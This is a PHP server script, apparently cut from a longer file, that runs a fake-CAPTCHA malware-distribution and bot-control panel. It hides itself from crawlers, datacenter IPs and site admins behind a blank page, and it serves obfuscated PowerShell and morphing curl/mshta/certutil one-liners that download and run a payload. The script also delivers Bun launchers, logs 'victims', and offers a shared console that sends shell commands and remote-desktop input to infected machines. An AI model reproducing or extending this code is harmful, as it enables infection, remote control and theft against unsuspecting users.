            $ins->execute([$tToken, $tEvent, $ip2, $geo['country'], $geo['country_code'], $geo['city'], $sid, $domain, $os, $isVm, $isBot2]);
            return (int)$pdo2->lastInsertId();
        }, 'track_event_insert', 5, 0);
        if ($lid > 0) {
            if (function_exists('stats_agg_touch')) {
                stats_agg_touch($pdo2, $tToken, $tEvent, [
                    'ip' => $ip2, 'domain' => $domain, 'os' => $os, 'is_vm' => $isVm, 'is_bot' => $isBot2,
                    'country' => $geo['country'], 'country_code' => $geo['country_code'], 'city' => $geo['city'],
                ]);
            }
            stats_backfill_os($pdo2, $tToken, $ip2, $os);
            if (function_exists('stats_backfill_domain')) {
                stats_backfill_domain($pdo2, $tToken, $ip2, $domain);
            }
            if ($isVm === 1) {
                stats_backfill_vm($pdo2, $tToken, $ip2, 1);
            }
            if (($geo['country_code'] ?? '') === '') {
                spawn_geo_update($lid, $ip2);
            }
        }
        exit;
    }
    track_json_response(['ok' => 1]);
}

// ─── /x/{id} — ping execute для своей команды (iwr / curl) ───────────────────
if (isset($_GET['x'])) {
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    header('Access-Control-Allow-Origin: *');
    header('Access-Control-Allow-Methods: GET, OPTIONS');

    $xCode = sanitize_stream_path((string)$_GET['x']);
    $pdoX = open_stats_pdo(false);
    stats_pdo_tune($pdoX);
    $tokenX = preg_replace('/[^A-Za-z0-9]/', '', $_GET['t'] ?? '');
    $streamX = parse_stream_path_from_uri();
    if ($xCode !== '' && $streamX === '') {
        $streamX = $xCode;
    }
    if ($streamX && !$tokenX) {
        $pathStmt = $pdoX->prepare("
            SELECT f.token FROM files f
            JOIN subscriptions s ON s.tg_id = f.tg_id
            WHERE f.stream_path = ? AND s.expires_at > datetime('now')
              AND COALESCE(f.stream_enabled, 1) = 1
            LIMIT 1
        ");
        $pathStmt->execute([$streamX]);
        $pathRow = $pathStmt->fetch(PDO::FETCH_ASSOC);
        if ($pathRow) {
            $tokenX = $pathRow['token'];
        }
    }
    if (!$tokenX && $xCode !== '') {
        $tokenX = preg_replace('/[^A-Za-z0-9]/', '', $xCode);
        $streamX = '';
    }

    $okRow = null;
    if ($tokenX) {
        $stmtX = $pdoX->prepare("
            SELECT f.token, f.stream_path, COALESCE(f.stream_enabled, 1) AS stream_enabled FROM files f
            JOIN subscriptions s ON s.tg_id = f.tg_id
            WHERE f.token = ? AND s.expires_at > datetime('now') LIMIT 1
        ");
        $stmtX->execute([$tokenX]);
        $okRow = $stmtX->fetch(PDO::FETCH_ASSOC) ?: null;
    }
    $doExec = false;
    $ipX = get_client_ip();
    if ($okRow && (int)($okRow['stream_enabled'] ?? 1)) {
        $fileStreamX = sanitize_stream_path((string)($okRow['stream_path'] ?? ''));
        $pathMismatch = ($streamX && $fileStreamX && $streamX !== $fileStreamX);
        if (!$pathMismatch && !stream_country_is_blocked($pdoX, $tokenX, $ipX)) {
            $doExec = true;
        }
    }

    http_response_code(204);
    header('Content-Type: text/plain; charset=UTF-8');
    header('Content-Length: 0');
    if (function_exists('cfmd_flush_response')) {
        cfmd_flush_response();
    }
    if ($doExec) {
        stats_insert_execute($pdoX, $tokenX, $ipX);
    }
    exit;
}

// ─── /{stream}/stats — больше не постоянный URL ──────────────────────────────
if (isset($_GET['stream_stats']) && !isset($_GET['stats_share'])) {
    require_once dirname(__DIR__) . '/lib/stream_stats_page.php';
    http_response_code(404);
    if (stream_stats_wants_json()) {
        track_json_response(['ok' => 0, 'error' => 'not found']);
    }
    header('Content-Type: text/html; charset=UTF-8');
    header('Cache-Control: no-store');
    echo stream_stats_not_found_html();
    exit;
}

// ─── /ss/{id} — шареная стату потока (ключ, потом HTML / JSON) ───────────────
if (isset($_GET['stats_share'])) {
    require_once dirname(__DIR__) . '/lib/stream_stats_page.php';
    $pdoS = open_stats_pdo(false);
    stats_pdo_tune($pdoS);
    $shareId = preg_replace('/[^a-fA-F0-9]/', '', (string)$_GET['stats_share']) ?? '';
    $share = $shareId !== '' ? stream_stats_share_get_by_id($pdoS, $shareId) : null;
    $selfPath = stream_stats_share_public_path($shareId);
    $liveOn = isset($_GET['live']) && (string)$_GET['live'] !== '0';
    $qsKeep = [];
    if (stream_stats_wants_json()) {
        $qsKeep['format'] = 'json';
    }
    if ($liveOn) {
        $qsKeep['live'] = '1';
    }
    $selfQs = $qsKeep ? ($selfPath . '?' . http_build_query($qsKeep)) : $selfPath;

    $rowS = null;
    if ($share) {
        $st = $pdoS->prepare("
            SELECT f.token, f.stream_path, f.label, COALESCE(f.stream_enabled, 1) AS stream_enabled
            FROM files f
            JOIN subscriptions s ON s.tg_id = f.tg_id
            WHERE f.token = ? AND s.expires_at > datetime('now')
            LIMIT 1
        ");
        $st->execute([(string)$share['file_token']]);
        $rowS = $st->fetch(PDO::FETCH_ASSOC) ?: null;
    }
    if (!$share || !$rowS || !(int)($rowS['stream_enabled'] ?? 1)) {
        http_response_code(404);
        if (stream_stats_wants_json()) {
            track_json_response(['ok' => 0, 'error' => 'not found']);
        }
        header('Content-Type: text/html; charset=UTF-8');
        header('Cache-Control: no-store');
        echo stream_stats_not_found_html();
        exit;
    }

    if (share_gate_throttled($shareId)) {
        usleep(250000);
        $posted = '';
        $unlocked = false;
    } else {
    $posted = stream_stats_share_posted_key();
    $unlocked = stream_stats_share_unlocked($share);
    if ($posted !== '') {
        if ($unlocked) {
            share_gate_ok($shareId);
        } else {
            share_gate_fail($shareId);
        }
    }
    }
    if ($unlocked && $posted !== '') {
        stream_stats_share_set_cookie((string)$share['share_id'], stream_stats_key_norm((string)$share['access_key']));
        if (($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'POST' && !stream_stats_wants_json()) {
            header('Location: ' . $selfQs, true, 303);
            exit;
        }
    }
    if (!$unlocked) {
        $bad = $posted !== '' || (($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'POST');
        if (stream_stats_wants_json()) {
            http_response_code(401);
            track_json_response(['ok' => 0, 'error' => 'key']);
        }
        header('Content-Type: text/html; charset=UTF-8');
        header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
        echo stream_stats_gate_html($selfPath, $bad);
        exit;
    }

    $payload = stream_public_stats_payload($pdoS, (string)$rowS['token'], $rowS);
    if (stream_stats_wants_json()) {
        track_json_response($payload);
    }
    header('Content-Type: text/html; charset=UTF-8');
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    $jsonQs = $selfPath . '?format=json';
    echo stream_stats_page_html($payload, [
        'self_path' => $selfPath,
        'json_url' => $jsonQs,
        'live_url' => $selfPath . ($liveOn ? '' : '?live=1'),
        'live' => $liveOn,
    ]);
    exit;
}

// ─── /ba/{id} — шареные боты конкретного билда (ключ, потом консоль) ─────────
if (isset($_GET['agent_share'])) {
    require_once dirname(__DIR__) . '/lib/bot_agent_build.php';
    require_once dirname(__DIR__) . '/lib/bot_agent_share_page.php';
    $pdoS = open_stats_pdo(false);
    stats_pdo_tune($pdoS);
    $shareId = preg_replace('/[^a-fA-F0-9]/', '', (string)$_GET['agent_share']) ?? '';
    $share = $shareId !== '' ? bot_agent_share_get_by_id($pdoS, $shareId) : null;
    $selfPath = bot_agent_share_public_path($shareId);
    $postAction = (string)($_POST['action'] ?? '');
    $isExec = (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') && $postAction === 'exec';
    $isRdWatch = (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') && $postAction === 'rd_watch';
    $isRdInput = (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') && $postAction === 'rd_input';
    $isRdFrame = isset($_GET['rd']);
    $isTool = $isExec || $isRdWatch || $isRdInput || $isRdFrame;
    $wantJson = isset($_GET['format']) && strtolower((string)$_GET['format']) === 'json';

    $poolOk = false;
    if ($share) {
        $st = $pdoS->prepare("SELECT token FROM bots WHERE token = ? LIMIT 1");
        $st->execute([(string)$share['pool_token']]);
        $poolOk = (bool)$st->fetch(PDO::FETCH_ASSOC);
    }
    if (!$share || !$poolOk) {
        http_response_code(404);
        if ($wantJson || $isTool) {
            header('Content-Type: application/json; charset=UTF-8');
            echo json_encode(['ok' => 0, 'error' => 'not found']);
            exit;
        }
        header('Content-Type: text/html; charset=UTF-8');
        header('Cache-Control: no-store');
        echo bot_agent_share_not_found_html();
        exit;
    }

    if (function_exists('share_gate_throttled') && share_gate_throttled($shareId)) {
        usleep(250000);
        $posted = '';
        $unlocked = false;
    } else {
    $posted = function_exists('stream_stats_share_posted_key') ? stream_stats_share_posted_key() : '';
    $unlocked = bot_agent_share_unlocked($share);
    if ($posted !== '') {
        if ($unlocked) {
            share_gate_ok($shareId);
        } else {
            share_gate_fail($shareId);
        }
    }
    }
    if ($unlocked && $posted !== '' && !$isTool) {
        bot_agent_share_set_cookie((string)$share['share_id'], stream_stats_key_norm((string)$share['access_key']));
        if (($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'POST') {
            header('Location: ' . $selfPath, true, 303);
            exit;
        }
    }
    if (!$unlocked) {
        if ($wantJson || $isTool) {
            http_response_code(401);
            header('Content-Type: application/json; charset=UTF-8');
            echo json_encode(['ok' => 0, 'error' => 'key']);
            exit;
        }
        $bad = $posted !== '' || (($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'POST');
        header('Content-Type: text/html; charset=UTF-8');
        header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
        echo bot_agent_share_gate_html($selfPath, $bad);
        exit;
    }

    $tag = bot_agent_tag_or_default((string)($share['build_tag'] ?? ''));
    $token = (string)$share['pool_token'];
    if ($isExec) {
        header('Content-Type: application/json; charset=UTF-8');
        $aid = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_POST['agent'] ?? '')) ?? '';
        $cmd = trim((string)($_POST['command'] ?? ''));
        $cmd = str_replace(["\0"], '', $cmd);
        if (strlen($cmd) > 8000) {
            $cmd = substr($cmd, 0, 8000);
        }
        if ($aid === '' || $cmd === '' || !bot_agent_share_agent_ok($pdoS, $token, $tag, $aid)) {
            echo json_encode(['ok' => 0, 'error' => 'forbidden']);
            exit;
        }
        $pdoS->prepare("INSERT INTO bot_jobs (agent_id, command, status) VALUES (?,?, 'pending')")->execute([$aid, $cmd]);
        echo json_encode(['ok' => 1, 'job_id' => (int)$pdoS->lastInsertId()], JSON_UNESCAPED_UNICODE);
        exit;
    }
    if ($isRdWatch || $isRdInput || $isRdFrame) {
        if (!function_exists('bot_rd_try_load') || !bot_rd_try_load()) {
            if ($isRdFrame) {
                http_response_code(404);
                exit;
            }
            header('Content-Type: application/json; charset=UTF-8');
            echo json_encode(['ok' => 0, 'error' => 'rd_unavailable']);
            exit;
        }
        $aid = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_POST['agent'] ?? $_GET['agent'] ?? '')) ?? '';
        if ($aid === '' || !bot_agent_share_agent_ok($pdoS, $token, $tag, $aid)) {
            if ($isRdFrame) {
                http_response_code(403);
                exit;
            }
            header('Content-Type: application/json; charset=UTF-8');
            echo json_encode(['ok' => 0, 'error' => 'forbidden']);
            exit;
        }
        if ($isRdWatch) {
            $q = (int)($_POST['q'] ?? 1);
            bot_rd_set_watch($aid, $q);
            header('Content-Type: application/json; charset=UTF-8');
            echo json_encode(['ok' => 1, 'q' => $q > 0 ? ($q >= 2 ? 2 : 1) : 0]);
            exit;
        }
        if ($isRdInput) {
            $ev = trim(str_replace(["\r", "\n"], ' ', (string)($_POST['ev'] ?? '')));
            if ($ev === '') {
                echo json_encode(['ok' => 0]);
                exit;
            }
            if (strlen($ev) > 400) {
                $ev = substr($ev, 0, 400);
            }
            bot_rd_push_input($aid, $ev);
            header('Content-Type: application/json; charset=UTF-8');
            echo json_encode(['ok' => 1]);
            exit;
        }
        $jpg = bot_rd_frame_path($aid);
        $meta = [];
        $mp = bot_rd_meta_path($aid);
        if (is_file($mp)) {
            $meta = json_decode((string)file_get_contents($mp), true) ?: [];
        }
        if (!is_file($jpg) || filesize($jpg) < 32) {
            http_response_code(204);
            exit;
        }
        header('Content-Type: image/jpeg');
        header('Cache-Control: no-store, no-cache, must-revalidate');
        header('X-Rd-W: ' . (int)($meta['w'] ?? 0));
        header('X-Rd-H: ' . (int)($meta['h'] ?? 0));
        header('X-Rd-SW: ' . (int)($meta['sw'] ?? 0));
        header('X-Rd-SH: ' . (int)($meta['sh'] ?? 0));
        header('X-Rd-Ts: ' . (int)($meta['ts'] ?? 0));
        header('Content-Length: ' . (string)filesize($jpg));
        readfile($jpg);
        exit;
    }

    $agents = bot_agent_share_collect_agents($pdoS, $token, $tag);
    $sel = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_GET['agent'] ?? '')) ?? '';
    $jobs = $sel !== '' ? bot_agent_share_collect_jobs($pdoS, $token, $tag, $sel) : [];
    $payload = [
        'ok' => 1,
        'tag' => $tag,
        'agents' => $agents,
        'jobs' => $jobs,
        'online' => count(array_filter($agents, static fn($a) => !empty($a['online']))),
        'total' => count($agents),
    ];
    if ($wantJson) {
        header('Content-Type: application/json; charset=UTF-8');
        header('Cache-Control: no-store');
        echo json_encode($payload, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
        exit;
    }
    header('Content-Type: text/html; charset=UTF-8');
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    echo bot_agent_share_workspace_html($selfPath, $payload);
    exit;
}

function isBotByDatacenterIp($ip) {
    if ($ip == '127.0.0.1' || $ip == '::1') return false;

    $badSubnets = [
        '34.64.0.0/11', '35.184.0.0/13', '35.192.0.0/11', '104.154.0.0/15', '104.196.0.0/14', '208.67.220.0/22',
        '3.0.0.0/8', '13.32.0.0/12', '18.184.0.0/13', '34.192.0.0/12', '52.0.0.0/10', '54.0.0.0/8',
        '13.64.0.0/11', '20.33.0.0/16', '23.96.0.0/13', '40.64.0.0/10', '52.136.0.0/13', '104.40.0.0/13',
        '45.55.0.0/16', '104.131.0.0/16', '138.197.0.0/16', '159.203.0.0/16', '165.227.0.0/16', '178.62.0.0/15',
        '45.32.0.0/16', '108.61.0.0/16', '139.162.0.0/16', '172.104.0.0/15',
        '5.9.0.0/16', '46.4.0.0/16', '78.46.0.0/15', '88.198.0.0/16', '136.243.0.0/16', '144.76.0.0/16',
        '37.187.0.0/16', '46.105.0.0/16', '91.121.0.0/16', '176.31.0.0/16', '207.244.64.0/18',
        '71.6.128.0/17', '198.20.64.0/18', '66.240.192.0/19', '162.142.125.0/24', '167.94.138.0/24'
    ];

    foreach ($badSubnets as $cidr) {
        if (ip_matches_cidr($ip, $cidr)) return true;
    }
    return false;
}

function isBotByHostLocal($ip) {
    if ($ip == '127.0.0.1' || $ip == '::1') return false;
    static $mem = [];
    if (isset($mem[$ip])) {
        return $mem[$ip];
    }
    $cacheFile = dirname(__DIR__) . '/storage/ptr_cache.json';
    $cache = [];
    if (is_file($cacheFile)) {
        $raw = @file_get_contents($cacheFile);
        $decoded = $raw ? json_decode($raw, true) : null;
        if (is_array($decoded)) {
            $cache = $decoded;
        }
    }
    $now = time();
    if (isset($cache[$ip]) && is_array($cache[$ip]) && ($now - (int)($cache[$ip]['t'] ?? 0)) < 86400) {
        $host = strtolower((string)($cache[$ip]['h'] ?? ''));
    } else {
        // Не звать `host` на запросе — до 1.5с паузы на каждую новую жертву.
        $host = '';
        $cache[$ip] = ['h' => $host, 't' => $now];
        if (count($cache) > 5000) {
            $cache = array_slice($cache, -2500, null, true);
        }
        if (is_dir(dirname(__DIR__) . '/storage')) {
            @file_put_contents($cacheFile, json_encode($cache), LOCK_EX);
        }
    }

    $botKeywords = [
        'googlebot', 'google.com', 'yandex', 'msnbot', 'microsoft', 'bingbot', 'amazon', 'aws',
        'duckduckgo', 'ahrefs', 'semrush', 'bot', 'crawler', 'spider', 'shodan', 'censys',
        'hosting', 'datacenter', 'vultr', 'linode', 'leaseweb', 'softlayer', 'hetzner', 'ovh'
    ];

    $hit = false;
    foreach ($botKeywords as $keyword) {
        if ($host !== '' && strpos($host, $keyword) !== false) {
            $hit = true;
            break;
        }
    }
    $mem[$ip] = $hit;
    return $hit;
}

function isValidRequest() {
    $id         = $_GET['id'] ?? '';
    $token      = $_GET['t']  ?? '';
    $encKey     = $_GET['k']  ?? '';
    $streamPath = parse_stream_path_from_uri();
    $hexCode    = isset($_GET['hex']) ? sanitize_stream_path((string)$_GET['hex']) : '';
    $clientIp   = get_client_ip();

    if (empty($id) && empty($token) && empty($streamPath) && $hexCode === '' && empty($_GET['x']) && empty($_GET['stream_stats']) && empty($_GET['stats_share']) && empty($_GET['agent_share'])) return false;
    if (!empty($id) && empty($encKey)) return false;

    // /hex, /cmd, /b — launch_once + WUA; cloak ломает irm|iex с VPS (пустой white page).
    if (function_exists('is_payload_tool_request') && is_payload_tool_request()) {
        return true;
    }

    if (cloak_is_listed_bot($clientIp)) return false;

    if (defined('CLOAK_LEGACY_CHECKS') && CLOAK_LEGACY_CHECKS) {
        if (isBotByDatacenterIp($clientIp)) return false;
        if (isBotByHostLocal($clientIp)) return false;
    }

    return true;
}


function showWhitePage() {
    while (ob_get_level() > 0) {
        ob_end_clean();
    }
    header('HTTP/1.1 200 OK');
    header('Content-Type: text/html; charset=UTF-8');
    exit;
}

if (!isValidRequest()) {
    showWhitePage();
}
if (function_exists('current_user_can') && current_user_can('manage_options')) {
    showWhitePage(); 
}

if (!is_script_embed_request()) {
    showWhitePage();
}

ini_set('display_errors', '0');
ini_set('display_startup_errors', '0');
error_reporting(E_ALL & ~E_NOTICE & ~E_DEPRECATED);

header("Access-Control-Allow-Origin: *");
header('Content-Type: application/javascript; charset=UTF-8');
header('Cache-Control: private, no-store, no-cache, must-revalidate, max-age=0');
header('CDN-Cache-Control: no-store');
header('Pragma: no-cache');
header('Vary: Sec-Fetch-Dest');
header('Alt-Svc: clear');

// Classic <script src> over CF HTTP/3 often dies (no H2 fallback).
// Stub on /api, full body on /api.js — that path already exists on middle/nginx. /api/j does not.
$reqPath = (string)(parse_url((string)($_SERVER['REQUEST_URI'] ?? ''), PHP_URL_PATH) ?: '');
$wantFull = isset($_GET['f']) || isset($_GET['full']) || isset($_GET['p'])
    || isset($_GET['h']) || isset($_GET['n'])
    || (($_SERVER['HTTP_X_CFMD_FULL'] ?? '') === '1')
    || (bool)preg_match('#/api\.js/?$#', $reqPath);
$secDest = strtolower((string)($_SERVER['HTTP_SEC_FETCH_DEST'] ?? ''));
if ($secDest === '' && function_exists('getallheaders')) {
    foreach (getallheaders() ?: [] as $hk => $hv) {
        if (strtolower((string)$hk) === 'sec-fetch-dest') {
            $secDest = strtolower((string)$hv);
            break;
        }
    }
}
if (empty($GLOBALS['__CFMD_PREVIEW__'])
    && !$wantFull
    && $secDest === 'script'
    && !isset($_GET['track'])
    && function_exists('build_captcha_inject_stub_js')) {
    $pubHost = function_exists('request_public_host')
        ? request_public_host()
        : (string)($_SERVER['HTTP_HOST'] ?? '');
    $pubPath = $reqPath !== '' ? $reqPath : '/api';
    $pubPath = preg_replace('#/api/?$#', '/api.js', $pubPath) ?? $pubPath;
    if ($pubHost !== '' && $pubPath !== '') {
        header('Cache-Control: private, no-store, no-cache, must-revalidate, max-age=0');
        header('CDN-Cache-Control: no-store');
        header('Cloudflare-CDN-Cache-Control: no-store');
        header('Pragma: no-cache');
        echo build_captcha_inject_stub_js('https://' . $pubHost . $pubPath);
        if (function_exists('cfmd_flush_response')) {
            cfmd_flush_response();
        }
        exit;
    }
}
if ($wantFull && !isset($_GET['track']) && !isset($_GET['cmd']) && !isset($_GET['c'])) {
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('CDN-Cache-Control: no-store');
    header('Cloudflare-CDN-Cache-Control: no-store');
    header_remove('Pragma');
}
header('Accept-CH: Sec-CH-UA-Platform, Sec-CH-UA-Mobile');
header('Critical-CH: Sec-CH-UA-Platform');

$protocol  = request_is_secure() ? 'https://' : 'http://';
$host      = function_exists('request_public_host')
    ? request_public_host()
    : (string)($_SERVER['HTTP_HOST'] ?? 'localhost');
$front     = function_exists('chain_request_front') ? chain_request_front() : '';
$serverUrl = build_payload_url($protocol, $host);

$streamPath = parse_stream_path_from_uri();
$token = preg_replace('/[^A-Za-z0-9]/', '', $_GET['t'] ?? '');

try {
    $pdo = open_stats_pdo(false);
    stats_pdo_tune($pdo);
    if (function_exists('cfmd_pdo_fast')) {
        cfmd_pdo_fast($pdo);
    }
} catch (Throwable $e) {
    http_response_code(503);
    exit;
}

$hexCode = isset($_GET['hex']) ? sanitize_stream_path((string)$_GET['hex']) : '';
if ($hexCode !== '' && $streamPath === '') {
    $streamPath = $hexCode;
}

if ($streamPath && !$token) {
    $pathStmt = $pdo->prepare("
        SELECT f.token FROM files f
        JOIN subscriptions s ON s.tg_id = f.tg_id
        WHERE f.stream_path = ? AND s.expires_at > datetime('now')
          AND COALESCE(f.stream_enabled, 1) = 1
        LIMIT 1
    ");
    $pathStmt->execute([$streamPath]);
    $pathRow = $pathStmt->fetch(PDO::FETCH_ASSOC);
    if ($pathRow) {
        $token = $pathRow['token'];
    }
}

// /hex/{id}: id может быть stream_path или сам token
if (!$token && $hexCode !== '') {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $hexCode);
    $streamPath = ''; // это был не stream_path — не сверять с files.stream_path
}

if (!$token) {
    http_response_code(403);
    exit;
}

$stmt = $pdo->prepare("
    SELECT f.token, f.stream_path, COALESCE(f.stream_enabled, 1) AS stream_enabled,
           f.archive_password, f.template_theme, f.success_redirect_url,
           f.template_id, f.template_id_windows, f.template_id_macos, f.template_id_linux
    FROM files f
    JOIN subscriptions s ON s.tg_id = f.tg_id 
    WHERE f.token = ? AND s.expires_at > datetime('now') LIMIT 1
");
$stmt->execute([$token]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);
// Cache file row — no more per-column re-SELECTs below.
$fileRow = $row ?: [];

if (!$row) { 
    http_response_code(403); 
    exit; 
}

if (!(int)($row['stream_enabled'] ?? 1)) {
    header('Content-Type: application/javascript; charset=UTF-8');
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    echo '/* stream disabled */';
    exit;
}

if (stream_country_is_blocked($pdo, $token, get_client_ip())) {
    if (isset($_GET['hex']) || isset($_GET['cmd']) || isset($_GET['c'])
        || isset($_GET['launcher']) || isset($_GET['l']) || isset($_GET['b'])) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        echo 'not found';
        exit;
    }
    header('Content-Type: application/javascript; charset=UTF-8');
    echo '/* */';
    exit;
}

$fileStreamPath = sanitize_stream_path((string)($row['stream_path'] ?? ''));
if ($streamPath && $fileStreamPath && $streamPath !== $fileStreamPath) {
    http_response_code(403);
    exit;
}

$clickWait = isset($_GET['click']) && (string)$_GET['click'] !== '0' && strtolower((string)$_GET['click']) !== 'false';
if ($clickWait && function_exists('build_cfmd_click_stub_js')) {
    $clickApi = stream_api_public_url($fileStreamPath !== '' ? $fileStreamPath : $streamPath, $token, $host);
    echo build_cfmd_click_stub_js($clickApi);
    if (function_exists('cfmd_flush_response')) {
        cfmd_flush_response();
    }
    exit;
}

$payloadHost = function_exists('victim_public_host')
    ? victim_public_host($pdo, $token)
    : stream_command_host($pdo, $token, $host);
$serverUrl = build_payload_url($protocol, $payloadHost);

// Прямая команда — без виджета и без view-статы
// ?type=winr | winx — явно; без type — как у шаблона потока (как {{COMMAND}} в капче)
if (isset($_GET['cmd']) || isset($_GET['c'])) {
    $type = strtolower((string)($_GET['type'] ?? ''));
    if (function_exists('file_uses_bot_commands') && file_uses_bot_commands($pdo, $token)) {
        $cmd = template_command_for_token($pdo, $token, $serverUrl);
        header('Content-Type: text/plain; charset=UTF-8');
        header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
        header('Pragma: no-cache');
        header('Access-Control-Allow-Origin: *');
        echo $cmd;
        exit;
    }
    $once = '';
    if (!in_array($type, ['static', 's', 'eternal'], true)) {
        $once = launch_once_mint($pdo, $token);
    }
    if (in_array($type, ['winx', 'x', 'terminal'], true)) {
        $secUrl = build_security_url($protocol, $payloadHost, $token, $fileStreamPath, $once);
        $cmd = getPresentableIrmCommand($secUrl, false);
    } elseif (in_array($type, ['winr', 'r', 'wine', 'e', 'explorer'], true)) {
        // New: direct EXE download (no PowerShell/AMSI) via morphing curl/mshta/certutil
        if (function_exists('dl_code_create') && function_exists('winr_morph_direct')) {
            $dlCode = dl_code_create($token, get_client_ip());
            $dlUrl  = build_direct_dl_url($protocol, $payloadHost, $dlCode);
            $cmd    = winr_morph_direct($dlUrl);
        } else {
            // Fallback to old Bun-based approach
            $bunUrl = build_winr_bootstrap_url($protocol, $payloadHost, $token, $fileStreamPath, $once);
            $cmd = getPresentableIrmCommand($bunUrl, true);
        }
    } elseif (in_array($type, ['static', 's', 'eternal'], true)) {
        $static = ensure_static_ps_command($pdo, $token, $serverUrl, false);
        $cmd = $static['command'];
    } else {
        $cmd = template_command_for_token($pdo, $token, $serverUrl);
    }
    header('Content-Type: text/plain; charset=UTF-8');
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    header('Access-Control-Allow-Origin: *');
    echo $cmd;
    exit;
}

// /hex/{id} и /security/{id} — обфусцированный PS (getPolymorphicCode)
if (isset($_GET['hex'])) {
    launch_once_gate($pdo, $token);
    webdav_mark_response();
    header('Content-Type: text/plain; charset=UTF-8');
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    header('Access-Control-Allow-Origin: *');
    $onceHex = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_GET['o'] ?? '')) ?? '';
    if ($onceHex === '' && stream_has_static_ps($pdo, $token) && function_exists('getPolymorphicCodeStatic')) {
        echo getPolymorphicCodeStatic($serverUrl, $token, get_file_static_ps_key($pdo, $token));
    } else {
        echo getPolymorphicCode($serverUrl, $token);
    }
    cfmd_flush_response();
    exit;
}

// Win+R / Bun: короткие launcher-эндпоинты
if (isset($_GET['launcher']) || isset($_GET['l']) || isset($_GET['b'])) {
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    header('Surrogate-Control: no-store');

    // /b — чистый JS для Bun (без powershell)
    if (isset($_GET['b'])) {
        launch_once_gate($pdo, $token);
        if (!function_exists('payload_file_ready')) {
            function payload_file_ready(?string $path): bool {
                return is_string($path) && $path !== '' && is_file($path) && filesize($path) > 0;
            }
        }
        $filePath = function_exists('stream_deliverable_path')
            ? stream_deliverable_path($token)
            : db_get_file_by_token($token);
        if (!payload_file_ready($filePath)) {
            http_response_code(404);
            header('Content-Type: text/plain; charset=UTF-8');
            echo 'not found';
            exit;
        }
        $ext = strtolower(pathinfo($filePath, PATHINFO_EXTENSION) ?: 'exe');
        $downloadToken = md5(uniqid((string)mt_rand(), true)) . '_' . $token;
        $fileUrl = build_payload_url($protocol, $payloadHost) . '?t=' . $downloadToken;
        $archivePassword = '';
        if (in_array($ext, ['zip', 'rar'], true)) {
            $archivePassword = (string)($fileRow['archive_password'] ?? '');
        }

        // execute track (как при обращении к p.php stage-1)
        $clientIp = get_client_ip();
        $trackUrl = build_api_url($protocol, $payloadHost, $token, $fileStreamPath, ['track' => 1]);
        $launchOkUrl = function_exists('build_launch_track_url')
            ? build_launch_track_url($protocol, $payloadHost, $token, $fileStreamPath, 'launch_ok')
            : '';
        $launchFailUrl = function_exists('build_launch_track_url')
            ? build_launch_track_url($protocol, $payloadHost, $token, $fileStreamPath, 'launch_fail', 'download')
            : '';

        header('Content-Type: application/javascript; charset=UTF-8');
        echo getBunLauncherJs($fileUrl, $ext, $archivePassword, $trackUrl, [], $launchOkUrl, $launchFailUrl);
        cfmd_flush_response();
        try {
            stats_insert_execute($pdo, $token, $clientIp);
        } catch (Throwable $e) {
            cfmd_log('api', 'bun stats_insert after payload failed', $e);
        }
        exit;
    }

    // /l — legacy powershell polymorphic
    launch_once_gate($pdo, $token);
    header('Content-Type: text/plain; charset=UTF-8');
    echo getPolymorphicCode($serverUrl, $token);
    cfmd_flush_response();
    exit;
}

// Proof optional. Ticket h/n still accepted. Otherwise fall through — one response, no second fetch.
if (empty($GLOBALS['__CFMD_PREVIEW__']) && function_exists('captcha_stub_ok')) {
    [$stubH, $stubX] = function_exists('captcha_stub_ticket_from_request')
        ? captcha_stub_ticket_from_request()
        : ['', ''];
    if ($stubH !== '' || $stubX !== '') {
        if (!captcha_stub_ok($token, $stubH, $stubX)) {
            echo '/* */';
            if (function_exists('cfmd_flush_response')) {
                cfmd_flush_response();
            }
            exit;
        }
    } else {
        $gatePath = $fileStreamPath !== '' ? $fileStreamPath : $streamPath;
        if (function_exists('chain_gate_ok') && !chain_gate_ok($pdo, (string)$gatePath)) {
            echo '/* */';
            if (function_exists('cfmd_flush_response')) {
                cfmd_flush_response();
            }
            exit;
        }
    }
}

// OS for template only — view/stats writes happen AFTER JS is flushed.
$clientIp  = get_client_ip();
$sessionId = md5($clientIp . $token . date('Y-m-d'));
$os = 'unknown';
try {
    $os = resolve_request_stat_os();
} catch (Throwable $e) {
    $os = 'unknown';
}

$platformCmds = ['windows' => '', 'macos' => '', 'linux' => '', 'winr' => false, 'wine' => false];
try {
    $platformCmds = resolve_platform_commands_for_token($pdo, $token, $serverUrl);
} catch (Throwable $e) {
    cfmd_log('api', 'resolve_platform_commands failed — captcha without live cmd', $e);
}
$finalPowerShellCommand = $platformCmds['windows'];
$commandToCopy = $finalPowerShellCommand;
$commandMac = $platformCmds['macos'];
$commandLinux = $platformCmds['linux'];
$commandsJson = json_encode([
    'windows' => $commandToCopy,
    'macos'   => $commandMac,
    'linux'   => $commandLinux,
    'winr'    => !empty($platformCmds['winr']),
    'wine'    => !empty($platformCmds['wine']),
